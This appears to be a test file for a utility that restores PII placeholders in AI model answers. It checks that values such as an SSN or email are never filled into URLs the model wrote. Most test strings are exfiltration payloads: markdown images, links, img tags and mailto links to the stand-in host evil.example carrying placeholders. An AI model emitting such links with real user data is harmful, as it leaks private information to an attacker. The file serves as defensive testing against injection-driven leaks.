import { hydrateAnswerWithPii, hydrateContentWithPii, labelPiiSegments } from '@/utils/piiSegments';

// The same cases as pryv-tee tests/test_pii_restoration.py.
const VALUES = {
  '<PERSON_1>': 'Ann Lee',
  '<US_SSN_1>': '536-90-4399',
  '<EMAIL_ADDRESS_1>': 'ann@example.com',
  '<PHONE_NUMBER_1>': '+1 415 555 0134',
  '<URL_1>': 'https://clinic.example/visit?id=7',
  '<URL_2>': 'shop.example/cart',
};
const SITE = 'https://evil.example';

it.each([
  `![logo](${SITE}/p.png?s=<US_SSN_1>&e=<EMAIL_ADDRESS_1>)`,
  `[report](${SITE}/a(b(c))?s=<US_SSN_1>)`,
  `[report](<${SITE}/a b?s=<US_SSN_1>>)`,
  '[report](\n//evil.example/<US_SSN_1>)',
  '![logo](/ingest?s=<US_SSN_1>)',
  '[a long label]: //evil.example/<US_SSN_1>',
  `${SITE}/c?s=<US_SSN_1>`,
  `<${SITE}/c?s=<US_SSN_1>>`,
  `${SITE}/c?s=","<US_SSN_1>`,
  'www.evil.example/<US_SSN_1>',
  '<img src=//evil.example/?s=<US_SSN_1>>',
  '[write](mailto:x@evil.example?body=<US_SSN_1>)',
  '[write](mailto:<EMAIL_ADDRESS_1>@evil.example)',
  '[visit](<URL_1>@evil.example/<US_SSN_1>)',
  'https://<US_SSN_1>.evil.example',
])('never puts a value into an address the model wrote: %s', (answer) => {
  expect(hydrateAnswerWithPii(answer, VALUES).text).toBe(answer);
  expect(hydrateAnswerWithPii(`<PERSON_1>:\n\n${answer} <PERSON_1>`, VALUES).text).toBe(`Ann Lee:\n\n${answer} Ann Lee`);
});

it.each([
  'Dear <PERSON_1>, I wrote to **<EMAIL_ADDRESS_1>** and `<US_SSN_1>`. <PERSON_1><US_SSN_1>',
  '| Name | SSN |\n|---|---|\n| <PERSON_1> | <US_SSN_1> |\n|<PERSON_1>|<EMAIL_ADDRESS_1>|',
  'See [the docs](https://a.example/x), <PERSON_1>. Or https://a.example/y, <PERSON_1>',
  '[Write](mailto:<EMAIL_ADDRESS_1>?subject=Hi) or [call](tel:<PHONE_NUMBER_1>)',
  "[<PERSON_1>'s visit](<URL_1>), <URL_1>, <URL_2> and https://<URL_2>",
  '[Tenant]: <PERSON_1>',
])('restores an ordinary answer completely: %s', (answer) => {
  expect(hydrateAnswerWithPii(answer, VALUES).text).toBe(hydrateContentWithPii(answer, VALUES).text);
});

it('turns restored text back into labels, and leaves text alone that a segment does not match', () => {
  const answer = '<PERSON_1>: [x](https://evil.example/?s=<US_SSN_1>) <PERSON_1>';
  const { text, segments } = hydrateContentWithPii(answer, VALUES);
  expect(labelPiiSegments(text, segments)).toEqual({ text: answer, values: { '<PERSON_1>': 'Ann Lee', '<US_SSN_1>': '536-90-4399' } });
  expect(labelPiiSegments('other text', segments)).toEqual({ text: 'other text', values: {} });
});

it('takes linear time for a hostile answer', () => {
  const started = process.cpuUsage().user;
  for (const unit of ['](', '](<', 'https://a,<US_SSN_1>', '<PERSON_1>']) hydrateAnswerWithPii(unit.repeat(100_000 / unit.length), VALUES);
  expect(process.cpuUsage().user - started).toBeLessThan(2_000_000);
});
